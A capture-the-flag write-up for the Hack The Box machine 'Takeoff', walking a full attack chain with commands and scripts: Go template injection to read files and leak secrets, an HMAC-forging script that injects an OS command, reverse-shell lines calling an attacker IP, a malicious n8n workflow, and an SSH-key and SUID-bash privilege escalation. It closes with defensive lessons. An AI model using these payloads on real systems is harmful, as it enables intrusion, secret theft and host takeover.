# 🛡️ CTF Writeup — Takeoff

## 📌 Overview

* Platform: Hack The Box (HTB)
* Difficulty: Hard
* OS: Linux
* Objective: User flag / Root flag (Full compromise)

The target, **Takeoff**, hosts an airline booking web application ("HTB Airways Booking") built with HTMX and a Go backend. Initial enumeration revealed a JWT-based session mechanism and a PDF-generating "trip notes" feature vulnerable to Server-Side Template Injection (SSTI) in Go's template engine. SSTI provided arbitrary local file read, which exposed environment variables containing a signing key used for check-in QR codes. Reverse-engineering the QR code format (a Go `gob`-encoded, HMAC-SHA256-signed structure) allowed forging a QR code with a modified `NotifyCmd` field, leading to command injection and remote code execution as `www-data`. Post-exploitation of a co-located Docker container (n8n workflow automation) running as `root` enabled privilege escalation to `root` within that container, which was then leveraged to plant a SUID binary accessible from the host user `kpark`, completing privilege escalation to `root` on the host.

---

## 🔍 Enumeration

### 1. Initial Reconnaissance

Initial port scanning returned inconsistent results across machine resets — an early scan only showed port 22 open, so the box was reset and rescanned:

```bash
rustscan -a 10.129.208.125 -- -A
Open 10.129.208.125:22

rustscan -a 10.129.208.127 -- -A
Open 10.129.208.127:22
Open 10.129.208.127:80
```

Port 80 was initially unresponsive in the browser despite being open; a direct `curl` request confirmed the web server was serving content — an airline booking landing page ("HTB Airways Booking") built with HTMX, exposing a `/sign-up` link and several static JS assets (`htmx.min.js`, `airport-picker.js`, `seat-picker.js`, `profile-tabs.js`, `modal.js`). None of the static assets led anywhere immediately useful.

### 2. Further Enumeration

Directory and virtual-host fuzzing were used to map the attack surface:

```bash
ffuf -u http://10.129.208.127/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt
sign-up                 [Status: 200, Size: 2577, Words: 140, Lines: 16]
static                   [Status: 301, Size: 0,    Words: 1,   Lines: 1]
```

A virtual host, `takeoff.htb`, was identified and added to `/etc/hosts`. Subdomain fuzzing against it returned only noise (uniform `Size: 0` responses, filtered as false positives):

```bash
ffuf -u http://10.129.208.127/ -H "Host: FUZZ.takeoff.htb" -w /usr/share/seclists/Discovery/Web-Content/common.txt -fs 9356
```

After registering a test account and logging in, the application issued a JWT `session_token` cookie. Decoding it in CyberChef revealed:

```json
{
    "user_id": 2,
    "exp": 1797978172,
    "iat": 1797891772,
    "iss": "takeoff.htb"
}
```

This suggested a possible IDOR via `user_id` manipulation. Authenticated endpoint fuzzing was performed using the valid session cookie:

```bash
ffuf -u http://10.129.208.127/FUZZ -H 'Cookie: session_token=<REDACTED>' -w /usr/share/seclists/Discovery/Web-Content/common.txt
boards          [Status: 200]
dashboard       [Status: 200]
notifications   [Status: 200]
profile         [Status: 200]
search          [Status: 200]
sign-up         [Status: 200]
static           [Status: 301]
```

Manually tampering `user_id` to `1` and replaying the token against `/profile` (intercepted with Caido) redirected to the sign-in page, and a subsequent attempt against the password-change flow returned a broken/incomplete sign-in form embedded inside the profile page — an interesting anomaly, but it did not yield further access and was set aside.

The full booking flow (**Search → Select Seat → Payment → Ticket**) was then walked through. The resulting ticket page included a "notes" field that is rendered into a generated PDF — a strong candidate for template injection testing.

---

## 💥 Exploitation

### Vulnerability 1: Server-Side Template Injection (SSTI)

* Type: SSTI (Go `text/template` / `html/template`)
* Location: Ticket "notes" field, reflected into the server-generated PDF
* Impact: Arbitrary local file read (environment variables, system files) via LFI-style template directives

A battery of common SSTI payloads was submitted across several template syntaxes (Jinja2, Freemarker/JSP-style, ERB, and others) with no evaluation:

```
test {test} {7*7} [7*7] 7*7 ${7*7} ${{7*7}} {{7*7}} #{7*7}
```

Submitting payloads directly via Burp (bypassing URL-encoding issues present in the browser flow) ruled out an encoding artifact as the cause. The breakthrough came from testing Go template syntax:

```
{{ . }}  →  {0xc000180c80 0xc0003ca880}
```

The reflected struct pointers confirmed the backend uses **Go's `text/template`/`html/template` engine**. This was validated with:

```
{{printf "%s" "ssti"}}  →  ssti
```

Go templates do not support arbitrary command execution by default, so the next step was identifying any custom template functions exposed to the rendering context that could be abused for file access:

```
{{ .GetFile "/etc/passwd" }}  → (no output)
{{ .File "/etc/passwd" }}     → contents of /etc/passwd returned
```

This confirmed a custom `.File` method had been registered in the template's data context, providing **arbitrary local file read** (read-only — no code execution through this primitive alone). Enumerating further via the readable `/proc/self/environ` of the `www-data` process exposed two application secrets:

```
TICKET_VALIDATION_TOKEN=JvoSrD6DHjWwuwHMRPhElhOtCVH6h5sWuCjPh0WKmrAWAzYClpm2A1UikQQMfiAR
N8N_API_KEY=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIwNzU4NzZmZS05ZDVjLTRlYzMtOWZmZS1lMTE1OWJiNzkwZWEiLCJpc3MiOiJuOG4iLCJhdWQiOiJwdWJsaWMtYXBpIiwianRpIjoiYTRhZjI4MDQtNjlhYS00NzRkLWEyMTYtMDk5ZTRmZWJkZGJmIiwiaWF0IjoxNzg4MTk1NzEzfQ.RwDUTt7IRDTD9xjc944ioBnth2fupQtsimazdzLzAOo
```

### Vulnerability 2: Forged Check-In QR Code → Command Injection → RCE

* Type: Insecure deserialization / signature forgery leading to OS command injection
* Location: `/api/check-in` endpoint, consuming a Go `gob`-encoded, HMAC-SHA256-signed QR payload
* Impact: Remote code execution as `www-data`

Decoding a ticket's check-in QR code (via CyberChef, Base64) revealed a Go `gob`-encoded structure of type `VerifyTicketAuthenticity`, containing a JSON body followed by a trailing binary signature:

```json
{"PNR":"4WK6T3","Token":"d4418618fe6c855d873563446aba7bf5","Seat":"5B","Passenger":"test test","NotifyCmd":"check-in-notify --pnr 4WK6T3 --email test@test.com"}
```

The `NotifyCmd` field is executed server-side when the "Check In" button is submitted (captured via the rendered HTML form's `qr_data` field, intercepted on submission with Caido). This presented an avenue for OS command injection, provided the trailing signature could be forged.

**Forging approach — iterative:**

1. An initial attempt simply edited the decoded command in place (padding with spaces to preserve length) and re-encoded to Base64, without recalculating the signature. This failed outright, since the structure is integrity-protected.
2. Analysis of the trailing bytes showed a **32-byte HMAC-SHA256 signature** appended after the `gob`-encoded body. Using the leaked `TICKET_VALIDATION_TOKEN` as the HMAC key, a script was written to strip the old signature and recompute a new one over the modified body:

```python
import base64
import hmac, hashlib

with open("base64_decoded2.txt","rb+") as f:
    f.seek(-32, os.SEEK_END)
    f.truncate()
    f.seek(0, os.SEEK_SET)
    file_data = f.read()

key = b"JvoSrD6DHjWwuwHMRPhElhOtCVH6h5sWuCjPh0WKmrAWAzYClpm2A1UikQQMfiAR"
signature = hmac.new(key, file_data, hashlib.sha256).digest()
print(base64.b64encode(file_data + signature).decode())
```

   This attempt still failed because the initial editor-based in-place modification had corrupted the binary structure around the JSON boundary before the script ever ran.

3. A final, more robust script worked directly from the original Base64 QR payload, using a precise regex to locate the `NotifyCmd` field and padding the replacement command to the exact original length (preserving the `gob` length-prefix framing), then recomputing the HMAC over the untouched remainder of the structure:

```python
import base64
import hashlib
import hmac
import re
import sys
from urllib.parse import unquote

ORIGINAL_B64 = "<captured_qr_data, url-decoded>"
KEY = b"JvoSrD6DHjWwuwHMRPhElhOtCVH6h5sWuCjPh0WKmrAWAzYClpm2A1UikQQMfiAR"
NEW_COMMAND = "bash -c 'id > /tmp/pwned.txt'"

raw = base64.b64decode(unquote(ORIGINAL_B64))
sig_old, body_old = raw[-32:], raw[:-32]

assert hmac.new(KEY, body_old, hashlib.sha256).digest() == sig_old

m = re.search(rb'\{"PNR":[^\x00]*\}', body_old)
json_old = m.group(0)
offset = m.start()

old_cmd = re.search(rb'"NotifyCmd":"([^"]*)"', json_old).group(1)
new_cmd_padded = NEW_COMMAND.encode().ljust(len(old_cmd), b' ')

json_new = json_old.replace(old_cmd, new_cmd_padded, 1)
body_new = body_old[:offset] + json_new + body_old[offset + len(json_old):]
sig_new = hmac.new(KEY, body_new, hashlib.sha256).digest()

print(base64.b64encode(body_new + sig_new).decode())
```

Submitting the forged `qr_data` returned `"invalid base64: illegal base64 data at input byte 106"` when sent raw; URL-encoding the payload before submission (via Caido/Burp's encode-on-send feature) resolved this, and the server responded `302 Found` with the decoded JSON reflecting the injected `NotifyCmd`. Reading back `/tmp/pwned.txt` through the earlier SSTI file-read primitive confirmed execution:

```
{{ .File "/tmp/pwned.txt" }}
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

This confirmed **command injection as `www-data`**. A reverse shell command was forged and submitted using the same technique, resulting in an interactive shell:

```python
NEW_COMMAND = "bash -i >& /dev/tcp/10.10.15.248/4444 0>&1"
```

```bash
nc -lvnp 4444
www-data@takeoff:/opt/htb-airways/booking$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

The shell was stabilized with:

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
```

---

## 🔓 Privilege Escalation

### Local Enumeration

Process enumeration (`ps aux`, `ps axjf`) revealed Docker-managed containers running `mysqld` and an `n8n` workflow-automation instance:

```bash
ps axjf
/usr/bin/dockerd -H fd:// --containerd=/run/containerd/containerd.sock
 \_ docker-proxy ... -host-port 3306 -container-port 3306
 \_ docker-proxy ... -host-port 5678 -container-port 5678
 \_ containerd-shim ... mysqld
 \_ containerd-shim ... tini -- /docker-entrypoint.sh
      \_ node /usr/local/bin/n8n
```

```bash
netstat -tlnp
127.0.0.1:5678   LISTEN   (n8n)
127.0.0.1:3306   LISTEN   (mysql)
127.0.0.1:3000   LISTEN   htb-air (web app)
```

The previously leaked `N8N_API_KEY` was a strong candidate for authenticating to the locally-bound n8n REST API on port 5678.

### Identified Vector: n8n Workflow API → Arbitrary Command Execution (root in container)

The n8n public API was queried for existing workflows (none were found):

```bash
curl -X GET "http://127.0.0.1:5678/api/v1/workflows?active=true" -H "X-N8N-API-KEY: $KEY" -H "Accept: application/json"
{"data":[],"nextCursor":null}
```

A malicious workflow was created via the API containing an `executeCommand` node:

```bash
curl -sS -X POST "http://127.0.0.1:5678/api/v1/workflows" -H "X-N8N-API-KEY: $KEY" -H "Content-Type: application/json" -d @test.json
```

The first attempt (a bare `Execute Command` node with no trigger) could not be activated — n8n requires a trigger/webhook node for activation. The workflow was revised to include a `Webhook` trigger node chained to the `Execute Command` node:

```json
{
  "name": "pwn",
  "nodes": [
    {
      "parameters": {"path": "pwn", "responseMode": "lastNode", "httpMethod": "GET"},
      "name": "Webhook", "type": "n8n-nodes-base.webhook", "typeVersion": 1,
      "position": [250, 300], "id": "f54773c2-9a67-4484-b084-8b828a876015"
    },
    {
      "parameters": {"command": "nc 10.10.15.248 4443 -e /bin/sh"},
      "name": "Execute Command", "type": "n8n-nodes-base.executeCommand", "typeVersion": 1,
      "position": [450, 300], "id": "69738f7d-a31b-407e-aff4-eccf1dc29a54"
    }
  ],
  "connections": {"Webhook": {"main": [[{"node": "Execute Command", "type": "main", "index": 0}]]}},
  "settings": {}
}
```

An initial `bash -i >& /dev/tcp/...` payload in the `executeCommand` node failed silently ("Error in workflow"), suggesting the node's execution environment lacked bash-specific syntax support; switching to a plain `nc -e` payload succeeded. The workflow was activated and triggered via its webhook:

```bash
curl -sS -X POST "http://127.0.0.1:5678/api/v1/workflows/$ID/activate" -H "X-N8N-API-KEY: $KEY"
curl -sS "http://127.0.0.1:5678/webhook/pwn"
```

```bash
nc -lvnp 4443
Connection received on 10.129.250.248 38011
id
uid=0(root) gid=0(root) groups=0(root)
cat /root/user.txt
{user-flag}
```

Root inside this container, however, was scoped to the n8n container's own filesystem (owned on-disk by host UID 1001, mapped to `kpark` per `/etc/passwd`) — `/root` inside this shell was **not** the host's root directory.

### Privilege Escalation to Host User `kpark`

Since the container's `/root` directory (UID 1001) corresponded to the host user `kpark`, SSH access was established by planting an attacker-controlled public key:

```bash
# attacker:
ssh-keygen -t ed25519 -f ~/.ssh/takeoff_kpark -C "kpark@takeoff"

# inside the n8n container (writing as root to the UID-1001-owned home dir):
mkdir /root/.ssh
echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIKT4B+953aq2D3Pwa63eOaATWWQovwxQorsjWYIX8J+U kpark@takeoff' >> /root/.ssh/authorized_keys
chown -R 1001:1001 /root/.ssh
chmod 700 /root/.ssh
chmod 600 /root/.ssh/authorized_keys

# attacker:
ssh -i ~/.ssh/takeoff_kpark kpark@10.129.250.248
kpark@takeoff:~$ id
uid=1001(kpark) gid=1001(kpark) groups=1001(kpark)
```

### Host Privilege Escalation to `root`

With SSH access as `kpark`, host-level privilege escalation was pursued. SUID enumeration returned no directly exploitable binaries:

```bash
find / -perm -4000 2>/dev/null
/usr/bin/sudo /usr/bin/su /usr/bin/passwd /usr/bin/mount /usr/bin/umount ...
```

The key insight was that the n8n container's root context shared the host filesystem path for `kpark`'s home directory (bind-mounted/owned by UID 1001 on both sides). This allowed planting a SUID root binary from inside the container that would be executable by the unprivileged host user:

```bash
# via kpark's SSH session — stage a copy of bash in the shared home directory
kpark@takeoff:~$ cp /bin/bash /home/kpark/roottest

# back in the n8n-container root shell — set ownership and SUID bit
chown root:root /root/roottest
chmod u+s /root/roottest
```

```bash
# back in the host SSH session as kpark
kpark@takeoff:~$ ls -la roottest
-rwsr-xr-x 1 root root 1298416 Dec 26 13:20 roottest

kpark@takeoff:~$ ./roottest -p
roottest-5.2# id
uid=1001(kpark) gid=1001(kpark) euid=0(root) groups=1001(kpark)
roottest-5.2# cat /root/root.txt
{root-flag}
```

Full compromise achieved — effective root on the host via a SUID bash binary planted through the shared container/host filesystem namespace.

---

## Attack Flow

```mermaid
flowchart TD
    A[Port scan: 22, 80 open] --> B[Enumerate web app: HTB Airways Booking]
    B --> C[Discover takeoff.htb vhost, register account]
    C --> D[Decode session JWT, test IDOR - inconclusive]
    D --> E[Walk booking flow: Search to Seat to Payment to Ticket]
    E --> F[SSTI in PDF notes field - Go text/template]
    F --> G[Custom .File method found - arbitrary file read]
    G --> H[Leak TICKET_VALIDATION_TOKEN and N8N_API_KEY via /proc/self/environ]
    H --> I[Decode gob+HMAC-signed check-in QR code]
    I --> J[Forge NotifyCmd, recompute HMAC signature]
    J --> K[Command injection via /api/check-in - RCE as www-data]
    K --> L[Enumerate Docker containers: mysql, n8n]
    L --> M[Authenticate to n8n API with leaked key]
    M --> N[Create + activate malicious workflow - root in n8n container]
    N --> O[Plant SSH key in shared home dir - access as kpark]
    O --> P[Plant SUID bash via container root - escalate to host root]
```

---

## 🧠 Lessons Learned

* Go's `text/template`/`html/template` has a distinctive evaluation fingerprint (`{{ . }}` reflecting struct pointers) that differs from common SSTI payload sets (Jinja2/Twig/ERB); when standard payload lists fail, identifying the backend language/framework first narrows the correct syntax quickly.
* Custom template helper functions (like `.File`) are a common source of unintended file-read primitives in template engines that otherwise block arbitrary code execution by design — SSTI mitigation should include auditing every function exposed to the template context, not just blocking eval-style syntax.
* Secrets leaked through `/proc/self/environ` via a file-read primitive are a high-value target once LFI/SSTI is achieved; environment variables often carry signing keys, API keys, and credentials that unlock further attack chains.
* Integrity-protected serialized data (HMAC-signed `gob` structures, in this case) can still be forged once the signing key is recovered — the practical difficulty was in preserving exact byte-length/offset framing of the underlying binary format when editing fields, which required scripting rather than manual hex editing.
* Automation platforms like n8n, when exposed via API key and reachable from a compromised web app, function as a full RCE primitive once authenticated — `executeCommand` nodes combined with workflow activation/webhook triggers provide command execution with minimal setup.
* Shared UID/filesystem namespaces between a Docker container and the host (bind mounts or overlapping UID mappings) can completely undermine container isolation as a security boundary — root inside a container is operationally equivalent to root on the host if the container can write to host-owned, SUID-honoring filesystem paths.
* This chain illustrates a realistic enterprise pattern: internal automation tooling (n8n) and databases bound only to localhost are often assumed "safe" because they're not internet-facing, but any RCE on the front-end host collapses that boundary entirely.

---

## 🧩 Tools Used

* RustScan
* ffuf
* CyberChef
* Caido (HTTP interception/forging)
* Python (`hmac`, `hashlib`, `base64` — custom forging scripts)
* Netcat
* n8n REST API (`curl`)
* SSH (key-based access provisioning)

---

## ⚠️ Notes

* Flags are intentionally omitted (`[USER_FLAG]`, `[ROOT_FLAG]`) — see Editor's Notes below for the recovered plaintext flags found in the raw notes, pending confirmation before publishing.
* This writeup focuses on methodology and learning.
